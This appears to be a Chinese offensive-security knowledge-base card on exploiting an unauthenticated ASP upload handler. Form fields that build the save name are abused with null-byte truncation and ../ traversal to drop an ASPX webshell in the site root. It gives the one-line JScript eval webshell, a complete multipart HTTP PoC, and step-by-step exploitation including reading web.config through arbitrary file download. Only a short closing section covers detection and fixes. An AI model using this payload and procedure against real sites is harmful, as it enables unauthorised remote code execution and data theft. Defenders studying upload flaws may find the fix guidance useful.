---
id: web-generic-file-upload-asp-formfields-filename-nullbyte-traversal-aspx
title: ASP 上传点仅前端跳登录且保存名由 schyy/exid/idno/extend 表单字段拼接：空字节截断 + ../ 穿越把 .aspx 一句话写到站点根目录
type: scenario
domain: web
path: web/generic/file-upload
technique: asp-upload-formfields-savename-nullbyte-traversal-webshell
tags:
- asp
- aspnet
- iis
- file-upload
- null-byte
- path-traversal
- webshell
- unauth
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1007
  verified_at: '2026-11-22T22:49:32+08:00'
  notes: 已对照原文与关键截图核对。验证员修正三处与原文不符处：(1) 上传处理端点按截图（img16/img17：POST /admin/sys/upload2.asp、GET DownLoadFiles.asp?file=admin/sys/upload2.asp）应为 upload2.asp，非 upload.asp（upload.asp 仅为表单页），已改一句话结论/触发条件/利用步骤/PoC；(2) 后缀白名单按 img17 为 jpg/jpeg/JPG/JPEG/pdf，原卡漏 JPG 且误写 jpe，已改；(3) 空字节拼接示例按 schyy=../1&exid=1&idno=1.aspx<0x00> 应为 ../11.aspx\0.jpg（单层穿越到站点根），已由 ..\..\11.aspx 改为 ../11.aspx。其余：JS 前端跳转 login.asp、“档案已上传”、/photo/ 403、IIS 7.5、根目录 11.aspx 执行 whoami=iis apppool 均与 img15-20 一致；任意文件下载读 admin/web.config 泄露 connAdm_str 与 img04 一致。dedup 除自身外最高为不同实现的 ASP.NET 上传变体（related），非同链。原文未给 CMS 名称与版本，未设 affected_versions。未执行任何 PoC
url: /docs/web/generic/file-upload/web-generic-file-upload-asp-formfields-filename-nullbyte-traversal-aspx/
draft: false
kb_aliases:
- upload.form 拼接文件名
- schyy exid idno extend
- 上传成功但跳转登录
- 空字节截断上传
- ../ 穿越写 aspx
- 111.jpg 空字节
- 档案已上传
---

## 一句话结论

某 ASP 商城 CMS 的后台上传表单页为 `admin/sys/upload.asp`，其提交目标 `admin/sys/upload2.asp` 的上传处理不做服务端鉴权，上传逻辑先执行、之后才用 JavaScript 把浏览器跳转到 `login.asp`；其保存名由 `schyy`/`exid`/`idno`/`extend` 四个表单字段拼接再加原文件后缀（`upload.form(...)&...&"."&upfilename(...)`），扩展名白名单只检查上传的原文件（jpg/jpeg/JPG/JPEG/pdf）。在 `idno` 里放 `1.aspx<0x00>` 截断掉追加的 `.jpg`、在 `schyy` 里放 `../1` 穿越出 `/photo/` 目录，即可未授权把 JScript ASPX 一句话写到站点根目录并执行。

## 原理

- **前端跳转不等于鉴权**：上传成功后响应 HTML 只包含 `if (top.location == self.location) top.location = 'login.asp'` 之类的客户端跳转；服务器端在此之前已经完成文件写入。Burp 中可见响应为“档案已上传”并带登录跳转，文件落盘与跳转互不影响。
- **保存名拼接可控**：源码 `ufp = upload.form("schyy") & upload.form("exid") & upload.form("idno") & upload.form("extend") & "." & upfilename(ubound(upfilename))`，随后 `path = Server.mappath("/photo/" & ufp)`。四个字段全部来自请求，最终保存路径完全可控。
- **扩展名白名单只看原文件名**：代码先用 `split(file.filename,".")` 取上传文件的扩展名，只允许 `jpg/jpeg/JPG/JPEG/pdf`；它校验的是攻击者上传名 `111.jpg`，而最终保存名的扩展名由可控字段里的字符串决定，与校验结果不一致。
- **空字节截断**：`idno=1.aspx%00` 使拼接结果变为 `../11.aspx\0.jpg` 一类的字符串；`Server.MapPath`/`Scripting.FileSystemObject` 底层走 Win32 文件 API，遇到 `0x00` 截断，`.jpg` 被丢弃，实际落盘文件名以 `.asp`/`.aspx` 结尾。
- **目录穿越绕过 403**：`schyy=../1` 把 `/photo/` 下的相对路径带到上一级（站点根），因为 `/photo/` 目录默认拒绝访问（访问返回 403），而站点根的脚本可正常执行。
- **为什么能执行**：目标为 IIS + ASP/ASP.NET 共存环境，根目录允许解析 `.aspx`；上传内容是一个 ASPX JScript 一句话（`<%@ Page Language="Jscript"%><%eval(Request.Item["1"],"unsafe");%>`），访问根目录下生成的文件即可执行任意代码。

## 触发条件

- 目标为使用 `admin/sys/upload.asp` 表单、提交到 `upload2.asp` 处理之类老式 ASP 上传实现的 CMS；处理脚本无服务端鉴权或鉴权在文件写入之后，登录限制仅靠前端跳转。
- 扩展名白名单只基于原始上传文件名，最终保存名由客户端可控表单字段拼接。
- 运行在 IIS，允许 `.asp/.aspx` 解析；上传目录为 `/photo/` 且拒绝 Web 访问（403），但可通过 `../` 写到站点根。
- Windows 文件 API 对字符串内含 `0x00` 的路径按截断处理（经典 ASP/FSO 场景）。

## 利用步骤

1. 通过任意文件下载等入口读源码（如 `DownLoadFiles.asp?path=/&file=admin/web.config`）或目录枚举找到 `admin/sys/upload.asp`（表单页）及其提交目标 `admin/sys/upload2.asp`，读上传源码确认文件名拼接方式与扩展名白名单。
2. 准备图片马/一句话：上传文件名为 `111.jpg`，内容为 ASPX JScript 一句话：`<%@ Page Language="Jscript"%><%eval(Request.Item["1"],"unsafe");%>`。
3. 向 `/admin/sys/upload2.asp` 构造 multipart 请求：`schyy=../1`（穿越到站点根）、`exid=1`、`idno=1.aspx%00`（`0x00` 必须是原始字节）、`extend=` 空、`sf_upfile` 为上述文件。
4. 发送后响应提示“档案已上传”并跳转 `login.asp`，忽略跳转；实际文件写入 `/photo/../11.aspx`，即站点根 `11.aspx`。
5. 访问 `http://target/11.aspx?1=Response.Write(...)` 执行命令；用 webshell 客户端连接（JScript eval 马）。

## PoC

```http
POST /admin/sys/upload2.asp HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

------WebKitFormBoundary...
Content-Disposition: form-data; name="sf_upfile"; filename="111.jpg"
Content-Type: image/jpeg

<%@ Page Language="Jscript"%><%eval(Request.Item["1"],"unsafe");%>
------WebKitFormBoundary...
Content-Disposition: form-data; name="idno"

1.aspx<0x00>
------WebKitFormBoundary...
Content-Disposition: form-data; name="exid"

1
------WebKitFormBoundary...
Content-Disposition: form-data; name="schyy"

../1
------WebKitFormBoundary...
Content-Disposition: form-data; name="submit"

Submit
------WebKitFormBoundary...--
```

`0x00` 处必须是真实 NUL 字节（Burp 中用 `%00` 或十六进制编辑器插入）。响应包含“档案已上传”与 `location.replace('upload.asp?schyy=../1&exid=1&idno=1.aspx');`，随后访问站点根 `11.aspx`。

## 变体与关联

- **保存名字段变体**：任何“多个客户端参数拼接文件名/路径”的上传实现都可套用——先找源码中的拼接表达式，再决定哪一段用于穿越、哪一段用于截断或写入脚本后缀。
- **截断变体**：`0x00` 在 .NET/Java/PHP 现代版本通常会被拒绝（抛出异常或保留字符）；在经典 ASP/FSO、旧版 Windows API 上有效；PHP 需 multipart 原始 NUL 字节，字面 `%00` 无效，参见 [[web-generic-file-upload-php-multipart-filename-null-byte-truncation-waf-bypass]]。
- **目录穿越变体**：`../`、`..\`、多层 `....//` 等按 FSO/路径规范化差异尝试；本例用 `../` 直接从 `/photo/` 到站点根。
- **入口组合**：本例先由任意文件下载（`DownLoadFiles.asp` 的 `path`/`file` 参数）读取 `admin/web.config` 泄露数据库连接串并获取源码，再据此定位上传点；下载本身是常规路径参数读取，未做额外绕过，数据库端口未开放无法进一步利用。
- **关联**：[[web-generic-file-upload-filename-trailing-slash-waf-extension-bypass]]、[[web-generic-file-upload-php-content-disposition-parser-differential-waf-bypass]] 等文件名解析差异类卡片可组合使用。

## 检测与防御

- **修复**：上传接口先做服务端鉴权并 `return`，不要先写文件后跳转；保存名由服务端生成随机名+白名单后缀，禁止用客户端字段拼接路径；拒绝含 NUL、`..`、路径分隔符的文件名/字段；`Server.MapPath` 后校验最终路径必须位于上传目录内。
- **加固**：上传目录禁止脚本解析（IIS 中移除脚本映射或独立域名/对象存储）；上传目录不要依赖 403 隐藏，根目录也不应可写。
- **检测**：上传请求的 `idno/schyy` 等字段含 `%00`、`../`、`.asp`/`.aspx`；文件名与最终落盘名不一致；响应“档案已上传”但伴随 `login.asp` 跳转；站点根目录出现新的脚本文件。
- **审计**：看到 `upload.form(...)` 拼接保存路径、`Server.mappath` 拼用户输入、扩展名白名单只校验 `file.filename` 时直接判定为过滤与写入对象不一致。
